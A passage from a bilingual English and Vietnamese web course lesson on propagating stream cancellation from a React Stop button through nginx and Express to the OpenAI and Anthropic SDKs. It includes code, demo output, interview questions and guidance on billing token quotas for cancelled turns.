<li><strong>Audit nginx &amp; gateway settings alongside code:</strong> Alongside disabling buffering (from <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Lesson 3.3</a>), teams verify <code>proxy_ignore_client_abort off;</code> on AI streaming locations and set <code>proxy_read_timeout</code> (which measures only the idle gap between two consecutive reads from Express, not total stream duration) comfortably above their prefill wait and <code>: ping</code> heartbeat interval.</li>
<li><strong>Track cancel rate as a product &amp; prompt quality metric:</strong> Log structured metadata (<code>status</code>, <code>cancelReason</code>, <code>deltasSent</code>, <code>usageSource</code>, <code>durationMs</code> — never raw user prompts or PII). A sudden spike in users clicking Stop after 3 seconds is an early warning that your system prompt is too verbose or your model started hallucinating!</li>
<li><strong>Cost-cap safety on cancelled turns:</strong> Never rely solely on provider-reported <code>usage</code> for daily caps (remember from <code>cuongthai.com</code>: ledger numbers are estimates used to catch anomalies and enforce hard caps; we will dive deep into token counting and cost caps in <a href="/courses/llm-apps/learn?lessonSlug=llm-6-2-uoc-luong-chi-phi">Lesson 6.2</a>).</li>
<li><strong>Cross-stack note (Python / FastAPI):</strong> When you build the Python version in <a href="/courses/llm-apps/learn?lessonSlug=llm-9-1-backend-fastapi">Lesson 9.1</a> (and later in the <a href="/courses/fastapi">FastAPI course</a>), FastAPI's <code>StreamingResponse</code> checks <code>await request.is_disconnected()</code> inside the <code>async def</code> generator and closes the upstream <code>httpx</code> / SDK async stream inside <code>finally</code> — the exact same two-leg principle in Python! You can also review Node's core stream mechanics in <a href="/courses/nodejs/learn?lessonSlug=nodejs-3-3-stream">Node.js — Lesson 3.3</a>.</li>
</ul>

<p>Below is a production-ready nginx block plus a real-provider Express snippet using environment variables (never hardcode API keys). <em>(These two snippets are illustrative and not executed here — they require a live nginx daemon and a real LLM API key; the identical cancellation and signal-bridging behavior ran live in Demos 1 and 3 above.)</em></p>

<pre><code class="language-text"># Illustrative nginx location for AI streaming (not executed in sandbox)
location /api/ai/ {
    proxy_pass http://express_backend:4000;
    proxy_http_version 1.1;
    proxy_set_header Connection "";

    proxy_buffering off;               # Lesson 3.3: do not buffer SSE
    gzip off;                          # Lesson 3.3: do not compress SSE
    proxy_ignore_client_abort off;     # Lesson 3.4: MUST stay off so disconnects reach Express!
    proxy_read_timeout 100s;           # Max idle gap between 2 reads (not total stream time); pair with : ping to avoid Cloudflare 524
}</code></pre>

<pre><code class="language-javascript"><span class="tok-comment">// Illustrative production Express setup with real provider key from process.env (not executed here)</span>
import OpenAI from 'openai';

const openai = new OpenAI({
  apiKey: process.env.OPENAI_API_KEY,           <span class="tok-comment">// Never expose to frontend</span>
  baseURL: process.env.LLM_GATEWAY_BASE_URL,    <span class="tok-comment">// Optional gateway URL</span>
  maxRetries: 0,                                <span class="tok-comment">// Do not blindly auto-retry cancelled streams</span>
});
const MODEL_CHAT = process.env.LLM_MODEL_CHAT;  <span class="tok-comment">// Task -&gt; model mapping via env</span>

const serverShutdown = new AbortController();
process.on('SIGTERM', () =&gt; serverShutdown.abort(new Error('SERVER_SHUTDOWN')));

function createStreamSignal(res, maxMs = 90_000) {
  const clientAbort = new AbortController();
  const onClose = () =&gt; {
    if (!res.writableEnded) clientAbort.abort(new Error('CLIENT_DISCONNECTED'));
  };
  res.on('close', onClose);
  const timeoutSignal = AbortSignal.timeout(maxMs);
  const signal = AbortSignal.any([clientAbort.signal, timeoutSignal, serverShutdown.signal]);
  return {
    signal,
    clientAbort,
    timeoutSignal,
    cleanup: () =&gt; res.off('close', onClose),
  };
}</code></pre>

<h3>6. What interviewers will ask</h3>
<ol>
<li><strong>[Intern / Fresher] "In our React chat app, the user clicks Stop and we call <code>controller.abort()</code> on <code>fetch</code>. Does that stop us from paying OpenAI or Anthropic for the rest of the answer?"</strong>
  <ul>
  <li><strong>Model answer:</strong> No. Aborting <code>fetch</code> in the browser only closes Leg 1 (Browser ↔ Backend). Unless our Express backend listens to <code>res.on('close')</code> (checking <code>!res.writableEnded</code>) and triggers a backend <code>AbortController</code> passed via <code>{ signal }</code> to the LLM SDK, the backend keeps consuming the upstream stream as a zombie stream and pays for every remaining output token.</li>
  <li><strong>Follow-up "why":</strong> "Even if you abort Leg 2 right after token #10, do you pay zero tokens?" → No: you are typically still billed for prefilled input tokens and for output tokens generated up to the moment the provider notices TCP close (plus a few in-flight tokens; exact policy varies by provider, so check their official pricing and billing docs). Cancelling saves the un-generated remainder (as in Demo 1: stopping at 5 out of 105 chunks).</li>
  <li><strong>Common mistake:</strong> Thinking browser <code>AbortController</code> magically cancels upstream provider calls, or assuming cancellation automatically zeroes out prefilled input and already-generated output.</li>
  </ul>
</li>
<li><strong>[Fresher / 1 year] "You added <code>req.on('close', () =&gt; upstreamAbort.abort())</code> to a <code>POST /api/chat/stream</code> Express route using <code>express.json()</code>, and every stream cancels instantly. Why?"</strong>
  <ul>
  <li><strong>Model answer:</strong> In modern Node.js, <code>req</code> is the incoming request body stream. Middleware like <code>express.json()</code> reads the entire POST body to completion before our handler runs, so <code>req</code> emits <code>'close'</code> once the body stream ends — even while the client is still connected waiting for the SSE response. We must listen on <code>res.on('close')</code> and check <code>if (!res.writableEnded)</code> to distinguish a premature client disconnect from a normal <code>res.end()</code>.</li>
  <li><strong>Follow-up "why":</strong> "After passing <code>{ signal }</code> to OpenAI's Node SDK <code>chat.completions.create({ stream: true })</code>, why didn't our <code>catch</code> block run when the client disconnected mid-stream?" → Because OpenAI's <code>Stream</code> implementation catches <code>isAbortError</code> inside its async iterator and returns silently. You must explicitly check <code>signal.aborted</code> after the <code>for await</code> loop.</li>
  <li><strong>Common mistake:</strong> Relying on the deprecated <code>req.aborted</code> property (deprecated since Node 17; it only tracks request-body abort and is unreliable for detecting SSE disconnects after the body is read), or putting cancel handling only in <code>catch</code> and missing OpenAI's silent exit.</li>
  </ul>
</li>
<li><strong>[1–2 years] "When a stream is cancelled mid-flight, the provider never sends the final output <code>usage</code> summary (OpenAI skips the final usage chunk before <code>[DONE]</code>; Anthropic never reaches <code>message_delta</code>). How do you protect daily user token quotas and what do you store in PostgreSQL?"</strong>
  <ul>
  <li><strong>Model answer:</strong> Never charge quotas only in the <code>event: done</code> happy path — otherwise attackers can exploit the quota-bypass pattern we called Cancel-to-Bypass-Quota (an OWASP LLM10 Unbounded Consumption / Denial of Wallet risk). Pre-check and reserve estimated input tokens before calling the LLM, then inside <code>finally</code> bill either the provider's real <code>usage</code> (if completed; note Anthropic already provides <code>input_tokens</code> in <code>message_start</code>) or estimated tokens of the partial output forwarded so far (<code>usageSource: 'estimated_on_cancel'</code>), while releasing the user's concurrency slot. In PostgreSQL, persist partial plain-text replies with <code>status = 'cancelled'</code>, and when rebuilding history for the next turn either mark or omit the truncated assistant text (so it does not trigger prefill continuation or break alternating roles); for incomplete JSON or <code>tool_use</code> / <code>tool_calls</code>, discard the entire turn so no dangling tool call lacks its matching <code>tool_result</code> / <code>tool_call_id</code>.</li>
  <li><strong>Follow-up "why":</strong> "What if the user sends a second prompt before the first finishes?" → On the client, abort Turn 1 and bump a <code>turnId</code> guard so bubbles never interleave; on the server, enforce a concurrency limit or cancel the user's prior turn cleanly.</li>
  <li><strong>Common mistake:</strong> Recording 0 tokens on cancel, or forgetting to release the concurrency lock inside <code>finally</code>.</li>
  </ul>
</li>
<li><strong>[3+ years / Senior] "Behind Cloudflare and nginx, clicking Stop in React freezes the UI cleanly, yet our LLM provider dashboard still shows 1,500-token generations completing seconds later. How do you debug and fix every hop?"</strong>
  <ul>
  <li><strong>Model answer:</strong> Trace each hop systematically: (1) Browser DevTools Network — confirm the <code>POST /api/chat/stream</code> shows <code>canceled</code> immediately and <code>reader.cancel()</code> ran; (2) nginx config — verify <code>proxy_ignore_client_abort off;</code> (if someone turned it <code>on</code>, nginx shields Express from disconnects) and check <code>proxy_buffering off;</code>; (3) Express logs — verify <code>res.on('close')</code> fired with <code>!res.writableEnded</code> and triggered <code>AbortSignal.any([client, timeout, shutdown])</code>; (4) Provider SDK / HTTP client — confirm <code>signal</code> was actually passed in the 2nd options argument and that no custom proxy/gateway between Express and the provider is ignoring client closes; (5) Graceful deploys — wire <code>SIGTERM</code> into the same <code>AbortSignal.any</code> so container swaps do not orphan streams.</li>
  <li><strong>Follow-up "why":</strong> "Could Cloudflare or HTTP/2 multiplexing delay disconnect detection?" → Yes, proxies can buffer or batch reset frames briefly, which is why pairing client disconnect with a backend hard timeout (<code>AbortSignal.timeout</code>) and periodic heartbeat writes (<code>: ping</code>, which helps detect dead sockets sooner — only run while the stream is alive and <strong>always call <code>clearInterval</code> in <code>finally</code></strong> so timers never leak) acts as a second safety net.</li>
  <li><strong>Common mistake:</strong> Debugging only React code without checking nginx's <code>proxy_ignore_client_abort</code> or whether the SDK actually received the abort signal.</li>
  </ul>
</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
<li>Run all four demos in <code>chay/llm-3-4-huy-stream/</code> in order (<code>01-zombie-stream-vs-huy-xuyen-suot.mjs</code>, <code>02-client-abort-cac-pha-va-giu-text.mjs</code>, <code>03-bay-req-close-va-huy-hai-sdk.mjs</code>, <code>04-phong-thu-huy-de-tron-han-muc.mjs</code>) and compare the outputs on your own machine.</li>
<li>In a copy of <code>chay/llm-3-4-huy-stream/01-zombie-stream-vs-huy-xuyen-suot.mjs</code>, change <code>stopAfterDeltas</code> from <code>5</code> to <code>20</code> and inspect how <code>backendRead</code> and the saved chunk percentage change between <code>/api/chat/naive</code> and <code>/api/chat/cancellable</code>.</li>
<li>In a copy of <code>chay/llm-3-4-huy-stream/03-bay-req-close-va-huy-hai-sdk.mjs</code>, intentionally trigger <code>shutdownAbort.abort(new Error('SIGTERM'))</code> 100 ms into a stream and verify that <code>combinedSignal</code> cuts the upstream LLM call (<code>llm.huy=true</code>), logs <code>status=shutdown reason=SERVER_SHUTDOWN</code>, and sends <code>clientErr=SERVER_SHUTDOWN</code> to the client.</li>
<li>In a copy of <code>chay/llm-3-4-huy-stream/04-phong-thu-huy-de-tron-han-muc.mjs</code>, tighten <code>DAILY_TOKEN_CAP</code> to <code>70</code> and confirm which request number first returns HTTP <code>429 DAILY_QUOTA_EXCEEDED</code> while <code>activeSlotsAfter</code> remains <code>0</code>.</li>
</ol>
<p><strong>Done when:</strong> Your modified scripts run cleanly with zero hanging processes, <code>llm.huy</code> is <code>true</code> on every cancelled/shutdown stream, <code>activeSlotsAfter</code> is <code>0</code> after every test run, and you can explain in your own words why <code>req.on('close')</code> fails on <code>POST</code> routes with <code>express.json()</code>.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Zombie stream</span><span class="v">An orphaned backend LLM stream that keeps pulling and paying for tokens after the user already clicked Stop or closed the browser tab.</span></div>
<div class="kv"><span class="k">Prefill &amp; TTFT</span><span class="v">Prefill is the phase where the model reads the entire input prompt before generating token #1; TTFT (Time To First Token, see <a href="/courses/llm-apps/learn?lessonSlug=llm-3-1-vi-sao-streaming">Lesson 3.1</a>) is the wait until that first token arrives.</span></div>
<div class="kv"><span class="k">Two-leg cancellation</span><span class="v">Propagating abort across both Leg 1 (Browser → Backend via client <code>AbortController</code>) and Leg 2 (Backend → LLM provider via <code>res.on('close')</code> + server <code>AbortController</code>).</span></div>
<div class="kv"><span class="k"><code>writableEnded</code> vs <code>writableFinished</code> &amp; <code>premature</code></span><span class="v"><code>res.writableEnded</code> becomes <code>true</code> right when your code calls <code>res.end()</code>, while <code>res.writableFinished</code> becomes <code>true</code> after all data is flushed to the OS; if <code>res.on('close')</code> fires while <code>writableEnded</code> is still <code>false</code>, the disconnect is <code>premature</code>.</span></div>
<div class="kv"><span class="k"><code>AbortSignal.any()</code></span><span class="v">Built-in Web/Node API that merges multiple abort signals (client disconnect, hard timeout, server <code>SIGTERM</code> shutdown) into a single signal passed to the LLM SDK.</span></div>
<div class="kv"><span class="k">Silent abort exit</span><span class="v">OpenAI SDK's behavior where aborting a stream mid-loop exits <code>for await</code> cleanly without throwing, requiring an explicit <code>signal.aborted</code> check.</span></div>
<div class="kv"><span class="k">Cancel-to-Bypass-Quota (lesson term)</span><span class="v">A descriptive name coined in this lesson for an OWASP LLM10 (Unbounded Consumption / Denial of Wallet) pattern where a client aborts right before <code>event: done</code> to evade naive quota ledgers that only charge on final provider <code>usage</code>.</span></div>
<div class="kv"><span class="k"><code>proxy_ignore_client_abort</code></span><span class="v">Nginx directive that MUST stay <code>off</code> on AI streaming routes so client disconnects reach Express and stop upstream generation.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Calling <code>controller.abort()</code> in the browser only severs Browser ↔ Backend; without server-side bridging, Express keeps running a paid <strong>zombie stream</strong> all the way to completion.</li>
<li>On the client, store the active <code>AbortController</code> in a <code>useRef</code> (plus unmount cleanup), guard against overlapping turns with a monotonic <code>turnId</code>, preserve partial text as <code>status: 'stopped'</code>, and never show a red error or auto-retry when <code>controller.signal.aborted</code> is <code>true</code>.</li>
<li>On an Express <code>POST</code> route with <code>express.json()</code>, <strong>never</strong> rely on <code>req.on('close')</code> — listen on <code>res.on('close')</code> checking <code>!res.writableEnded</code>.</li>
<li>Combine client disconnect, hard timeout (<code>AbortSignal.timeout</code>), and graceful deploy shutdown (<code>SIGTERM</code>) using <code>AbortSignal.any()</code>, and pass that single signal to OpenAI or Anthropic SDKs.</li>
<li>Always inspect <code>signal.aborted</code> after <code>for await</code> because OpenAI's SDK exits silently on mid-stream abort (unlike Anthropic's <code>messages.stream()</code>, which throws <code>APIUserAbortError</code>).</li>
<li>Always pre-charge input tokens, bill estimated partial output tokens in <code>finally</code> when cancelled, release concurrency slots in <code>finally</code>, and keep nginx <code>proxy_ignore_client_abort off</code>. Next up: put all of Chapter 3 together in <a href="/courses/llm-apps/learn?lessonSlug=llm-3-5-lab">Lab 3 (Lesson 3.5)</a>!</li>
</ul>

<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/AbortController" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — AbortController &amp; AbortSignal</span><span class="lc-sub">Official reference for <code>AbortController</code>, <code>AbortSignal.any()</code>, and <code>AbortSignal.timeout()</code> across browsers and Node.js.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/Server-sent_events" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Server-Sent Events</span><span class="lc-sub">Protocol rules, stream lifecycle, and connection management for HTTP event streams.</span></span>
</a>
<a class="link-card" href="https://github.com/openai/openai-node" target="_blank" rel="noopener">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">OpenAI Node.js SDK (openai-node)</span><span class="lc-sub">Official SDK documentation covering streaming responses, request cancellation via <code>signal</code>, and <code>stream.controller.abort()</code>.</span></span>
</a>
<a class="link-card" href="https://docs.anthropic.com/en/api/messages" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">Anthropic Messages API Documentation</span><span class="lc-sub">Official specification for Claude streaming events, usage reporting, and stream helpers.</span></span>
</a>
<a class="link-card" href="https://genai.owasp.org/llm-top-10/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 for LLM Applications</span><span class="lc-sub">Security guidance including LLM10 (Unbounded Consumption) and defending against token/compute exhaustion attacks.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 3 · Bài 3.4 · Phản hồi dạng streaming</span>
<h2>Huỷ một stream LLM giữa chừng: từ nút Dừng trên trình duyệt tới tận API nhà cung cấp để khỏi đốt token thừa</h2>
<p class="lead">Ở <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Bài 3.3</a>, backend Express của bạn đã chuyển tiếp từng mẩu chữ từ LLM về trình duyệt qua SSE mà không gom đệm. Giờ hãy hình dung người dùng đọc hai dòng đầu, nhận ra mình hỏi nhầm ý, rồi bấm nút <strong>Dừng</strong> — hoặc tiện tay đóng luôn tab trình duyệt. Nếu bạn chỉ huỷ <code>fetch</code> ở trình duyệt, backend vẫn lặng lẽ chạy tiếp vòng lặp đọc LLM phía sau và thẻ ngân hàng của bạn trả tiền cho từng token thừa. Bài này dạy bạn nối trọn vẹn chuỗi huỷ hai chặng từ <code>AbortController</code> (bộ điều khiển huỷ) phía frontend, xuyên qua nginx và Express (<code>res.on('close')</code>), tới tận SDK OpenAI và Anthropic — đồng thời giữ nguyên phần chữ đã hiện và chặn trò lợi dụng nút Dừng để trốn hạn mức.</p>

<h3>1. Điều gì xảy ra khi người dùng bấm "Dừng" hoặc đóng tab — và cơn ác mộng "zombie stream" đốt tiền ngầm</h3>
<p>Hãy hình dung bạn gọi điện cho một thông dịch viên trực tiếp tính phí <strong>theo từng chữ nói ra</strong>, thông qua một trợ lý ngồi cạnh (chính là backend Express của bạn). Sau mười giây, bạn nhận ra mình hỏi nhầm đề tài nên cúp máy nội bộ với trợ lý rồi đi ra khỏi phòng. Nếu trợ lý quên báo cho thông dịch viên đầu dây bên kia dừng nói, vị thông dịch viên đó vẫn đọc trọn bài giải thích dài năm phút vào chiếc điện thoại bỏ không — và tính tiền bạn đủ từng chữ.</p>
<p>Đúng hệt lỗi đó xảy ra hằng ngày trong các ứng dụng AI, dân kỹ thuật gọi là <strong>zombie stream (luồng xác sống — luồng backend mồ côi vẫn tiếp tục kéo token từ nhà cung cấp LLM dù người dùng đã rời đi)</strong>. Trong một sản phẩm chat thật như <strong>LabFlow</strong> (trợ lý đặt phòng lab đồ án SWP391 của bạn), có <strong>ba tình huống đời thật</strong> khiến một stream bị cắt ngang:</p>
<ul>
<li><strong>Bấm nút Dừng (Stop) chủ động:</strong> Người dùng thấy AI bắt đầu trả lời lạc đề — hoặc đã thấy ngay số phòng lab mình cần ở câu đầu tiên — nên bấm "Dừng tạo" để khỏi chờ thêm.</li>
<li><strong>Đóng tab, bấm F5 tải lại trang, hoặc chuyển sang trang khác:</strong> Không có sự kiện bấm nút nào chạy cả; trình duyệt chỉ đơn giản đóng kết nối TCP (giao thức truyền tin mạng) xuống máy chủ.</li>
<li><strong>Gửi câu hỏi mới đè lên câu cũ (superseding prompt):</strong> Khi câu trả lời số 1 vẫn đang chảy chữ, người dùng sửa lại câu hỏi hoặc gõ ngay câu số 2. Nếu bạn không huỷ câu 1 trước khi mở câu 2, hai stream đua nhau đổ chữ trộn lẫn vào cùng một bong bóng chat.</li>
</ul>
<p>Một zombie stream làm bạn thiệt <strong>ba đường cùng lúc</strong>: (1) tốn oan output token (token đầu ra — thường có đơn giá trên mỗi triệu token cao hơn nhiều so với input token đầu vào), (2) giam kết nối mạng và RAM quý giá trên máy chủ nhỏ (cuongthai.com chạy cả hệ thống trên một VPS 6 GB RAM sau Cloudflare và nginx), và (3) chiếm chỗ slot đồng thời (concurrency slot) hoặc đụng trần tần suất gọi API (HTTP 429) khiến người dùng thật khác phải chờ.</p>

<div class="note-ct"><p><strong>Góc vận hành thật của cuongthai.com:</strong> Trên cuongthai.com, mọi lời gọi AI đi qua Cloudflare → nginx → Docker Compose (Next.js + Express + PostgreSQL + Redis) trên một VPS 6 GB RAM, có chốt trần token theo người/ngày và trần tiền theo ngày hai mức (mức mềm cắt việc chạy nền, mức cứng cắt tất cả). Nếu zombie stream vẫn tiếp tục sinh chữ sau khi người dùng đóng tab, nó âm thầm gặm ngân sách ngày và giam socket Express của những người dùng thật đang chờ.</p></div>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Chặng 1a</span><span class="lz-t">Người dùng kích hoạt dừng</span><span class="lz-d">Bấm nút Dừng (<code>clientAbort.abort()</code>), gửi câu hỏi mới đè lên, hoặc đóng hẳn tab trình duyệt.</span></div>
<div class="lz-step"><span class="lz-k">Chặng 1b</span><span class="lz-t">Trình duyệt cắt HTTP/TCP</span><span class="lz-d"><code>fetch</code> huỷ bộ đọc stream và đóng kết nối phía client tới Cloudflare và nginx.</span></div>
<div class="lz-step"><span class="lz-k">Cầu nối</span><span class="lz-t">Proxy chuyển tiếp tín hiệu cắt</span><span class="lz-d">Khi <code>proxy_ignore_client_abort off</code> (mặc định của nginx), nginx lập tức đóng kết nối tới Express.</span></div>
<div class="lz-step"><span class="lz-k">Chặng 2a</span><span class="lz-t">Express bắt sự kiện đóng sớm</span><span class="lz-d"><code>res.on('close')</code> nổ ra trong lúc <code>!res.writableEnded</code> và gọi <code>upstreamAbort.abort()</code>.</span></div>
<div class="lz-step"><span class="lz-k">Chặng 2b</span><span class="lz-t">SDK cắt socket tới LLM</span><span class="lz-d">SDK OpenAI/Anthropic huỷ luồng HTTP đi lên nhà cung cấp để model ngừng sinh các token còn lại.</span></div>
</div>

<h4>Chạy thử từng bước 1: Zombie stream vs huỷ xuyên suốt (đo thật trên Express 5 + OpenAI SDK)</h4>
<p><em>Lưu ý chung cho các demo trong bài:</em> Mọi output dưới đây chạy thật cục bộ với máy chủ LLM giả của khoá học (<code>cong-cu/llm-gia.mjs</code>) trên máy soạn macOS arm64, Node v26.8.1 (một lần chạy; thời gian mili-giây trên máy bạn sẽ khác). Câu chữ model thật sẽ khác, nhưng giao thức HTTP/SSE, hành vi <code>AbortController</code>, vòng đời socket Express 5 và SDK chính thức (<code>openai</code> v5.23.2 và <code>@anthropic-ai/sdk</code> v1.15.0) là y hệt ngoài production — trên máy bạn chỉ cần đổi <code>baseURL</code> và nạp khoá thật qua biến môi trường. (Node 22 LTS chạy thẳng tệp <code>.mjs</code> như dưới đây; nếu tự chuyển sang <code>.ts</code>, Node 22.18+ / 23.6+ chạy thẳng, bản 22 cũ hơn cần thêm cờ <code>--experimental-strip-types</code>.)</p>
<p>Ta đặt hai endpoint cạnh nhau trong <code>chay/llm-3-4-huy-stream/01-zombie-stream-vs-huy-xuyen-suot.mjs</code>: <code>/api/chat/naive</code> (quên bắt <code>res.on('close')</code>, không truyền <code>signal</code>) và <code>/api/chat/cancellable</code> (nối đủ hai chặng). Ở cả hai đường, client bấm Dừng ngay sau khi nhận 5 mẩu chữ (delta):</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/llm-3-4-huy-stream/01-zombie-stream-vs-huy-xuyen-suot.mjs (trích: so sánh naive vs cancellable)</span>
<span class="tok-comment">// ── 1. ENDPOINT NGÂY THƠ: quên nối tín hiệu huỷ xuống upstream LLM ──</span>
app.post('/api/chat/naive', async (req, res) =&gt; {
  const t0 = Date.now();
  res.status(200);
  res.setHeader('Content-Type', 'text/event-stream; charset=utf-8');
  res.setHeader('Cache-Control', 'no-cache, no-transform');
  res.setHeader('Connection', 'keep-alive');
  res.setHeader('X-Accel-Buffering', 'no');
  res.flushHeaders();

  <span class="tok-comment">// BẪY: không đăng ký res.on('close') và không tạo AbortController cho lời gọi LLM</span>
  const stream = await openai.chat.completions.create({
    model: 'MODEL_CHAT',
    stream: true,
    stream_options: { include_usage: true },
    messages: [{ role: 'user', content: req.body.message }],
  });

  let readCount = 0;
  for await (const chunk of stream) {
    const text = chunk.choices?.[0]?.delta?.content;
    if (text) {
      readCount++;
      sendSse(res, 'delta', { text }); <span class="tok-comment">// Dù client đã rời đi, vòng lặp vẫn kéo sạch mọi token!</span>
    }
  }
  sendSse(res, 'done', { finishReason: 'stop' });
  if (!res.writableEnded) res.end();
  serverStats.naive = { backendChunksRead: readCount, backendDurationMs: Date.now() - t0, finishedNormally: true };
});

<span class="tok-comment">// ── 2. ENDPOINT CHUẨN: bắt res.on('close') và huỷ lời gọi LLM ngay lập tức ──</span>
app.post('/api/chat/cancellable', async (req, res) =&gt; {
  const t0 = Date.now();
  res.status(200);
  res.setHeader('Content-Type', 'text/event-stream; charset=utf-8');
  res.setHeader('Cache-Control', 'no-cache, no-transform');
  res.setHeader('Connection', 'keep-alive');
  res.setHeader('X-Accel-Buffering', 'no');
  res.flushHeaders();

  const upstreamAbort = new AbortController();
  res.on('close', () =&gt; {
    if (!res.writableEnded) {
      upstreamAbort.abort(new Error('CLIENT_DISCONNECTED'));
    }
  });

  let readCount = 0;
  try {
    const stream = await openai.chat.completions.create(
      {
        model: 'MODEL_CHAT',
        stream: true,
        stream_options: { include_usage: true },
        messages: [{ role: 'user', content: req.body.message }],
      },
      { signal: upstreamAbort.signal },
    );

    for await (const chunk of stream) {
      if (upstreamAbort.signal.aborted) break;
      const text = chunk.choices?.[0]?.delta?.content;
      if (text) {
        readCount++;
        sendSse(res, 'delta', { text });
      }
    }
    if (!upstreamAbort.signal.aborted) sendSse(res, 'done', { finishReason: 'stop' });
  } catch (err) {
    if (!upstreamAbort.signal.aborted) {
      sendSse(res, 'error', { code: 'UPSTREAM_FAILED', message: err.message });
    }
  } finally {
    if (!res.writableEnded) res.end();
    serverStats.cancellable = {
      backendChunksRead: readCount,
      backendDurationMs: Date.now() - t0,
      upstreamAborted: upstreamAbort.signal.aborted,
      finishedNormally: !upstreamAbort.signal.aborted,
    };
  }
});</code></pre>

<pre><code class="language-bash">node chay/llm-3-4-huy-stream/01-zombie-stream-vs-huy-xuyen-suot.mjs</code></pre>
<div class="out">=== Demo 1: Zombie stream vs Huỷ xuyên suốt (client bấm Dừng sau 5 delta) ===
[A. Naive]       clientDeltas=5 (dừng ở 133ms) | backendRead=105 chunks | backendAlive=2079ms | llm.huy=false
[B. Cancellable] clientDeltas=5 (dừng ở 111ms) | backendRead=5 chunks | backendAlive=110ms | llm.huy=true
Giữ lại ở UI: "Hướng dẫn chi tiết quy"
Chênh lệch sinh thừa: 105 vs 5 chunks (tiết kiệm ~95% lượng chunk phía sau)
LLM nhatKy: [{"model":"MODEL_CHAT","stream":true,"trangThai":200,"huy":false},{"model":"MODEL_CHAT","stream":true,"trangThai":200,"huy":true}]</div>

<p>Nhìn kỹ hai dòng đo thật đó. Ở <strong>[A. Naive]</strong>, người dùng bấm dừng từ mốc <code>133 ms</code> sau 5 mẩu chữ, thế nhưng handler Express vẫn sống dai tới <code>2079 ms</code> (gần <strong>16 lần lâu hơn</strong>), kéo trọn cả <code>105 chunks</code> từ LLM, và nhật ký máy chủ LLM ghi <code>huy: false</code> — nghĩa là nhà cung cấp đã sinh đủ cả bài và tính tiền sạch sẽ. Ở <strong>[B. Cancellable]</strong>, Express nhận ra client cắt kết nối ngay ở <code>110 ms</code>, chặt đứt socket đi lên LLM, dừng đúng ở <code>5 chunks</code> (tiết kiệm ~95% lượng sinh phía sau), và phía LLM ghi <code>huy: true</code>.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — tưởng gọi <code>clientAbort.abort()</code> trong React là LLM tự dừng.</strong> Gọi <code>abort()</code> ở trình duyệt chỉ cắt <em>Chặng 1</em> (Trình duyệt ↔ Express). Node.js <strong>KHÔNG</strong> tự động truyền việc client đóng kết nối vào lời gọi <code>openai.chat.completions.create()</code> hay <code>fetch()</code> đi ra ngoài. Nếu backend không chủ động nối <code>res.on('close')</code> sang một <code>AbortController</code> phía server, mỗi cú bấm Dừng của người dùng sẽ đẻ ra một zombie stream vẫn tính tiền bình thường.</p></div>

<h3>2. Phía client: AbortController cho nút Dừng, đóng tab và chặn hai stream đè nhau</h3>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/react/learn?lessonSlug=rx-6-1-fetch">React — Bài 6.1 (Fetch trong effect, và vì sao đau đầu: MSW, cuộc đua đo thật, AbortController)</a>: cách <code>new AbortController()</code> ghép cặp <code>signal</code> với <code>abort()</code>, cách huỷ một request <code>fetch</code> đang bay (DevTools Network báo "canceled"), và vì sao phải kiểm tra <code>controller.signal.aborted</code> thay vì <code>err instanceof DOMException</code> để chạy đúng ở cả trình duyệt lẫn môi trường test. Thay vì nhắc lại cuộc đua GET trong <code>useEffect</code>, mục này đi thẳng vào <strong>những điểm đặc thù của chat LLM streaming</strong>.</p></div>

<p>Huỷ một stream chat AI ở frontend khác hẳn huỷ một request <code>GET</code> lấy JSON thông thường ở <strong>bốn điểm sống còn</strong>:</p>
<ol>
<li><strong>Kích hoạt bởi thao tác người dùng, lưu trong <code>useRef</code> — không đặt trong <code>useEffect</code>:</strong> Gửi tin nhắn chạy trong handler <code>onSubmit</code>, còn dừng chạy trong handler <code>onClick</code>. Bạn cất <code>AbortController</code> hiện hành vào một <code>useRef</code> (biến tham chiếu giữ nguyên qua các lần render mà không làm vẽ lại giao diện), và chỉ dùng đúng một <code>useEffect(() =&gt; () =&gt; controllerRef.current?.abort(), [])</code> để tự huỷ khi người dùng chuyển trang hoặc tháo component (unmount).</li>
<li><strong>Hai pha huỷ khác nhau trên dây mạng:</strong> Nếu người dùng bấm Dừng trong lúc model còn đang ở pha <em>prefill</em> (đọc xử lý toàn bộ prompt đầu vào trước khi sinh token #1 — tức khoảng chờ TTFT đã học ở <a href="/courses/llm-apps/learn?lessonSlug=llm-3-1-vi-sao-streaming">Bài 3.1</a>, trước khi nhận header HTTP 200), chính câu lệnh <code>await fetch(...)</code> sẽ ném lỗi huỷ. Nếu bấm Dừng <em>giữa lúc chữ đang chảy</em>, câu lệnh <code>await reader.read()</code> sẽ bị ngắt. Khối <code>try / catch / finally</code> của bạn phải xử lý êm cả hai pha và luôn gọi <code>reader.cancel()</code> + <code>reader.releaseLock()</code> trong <code>finally</code> để không rò rỉ khoá luồng (stream lock).</li>
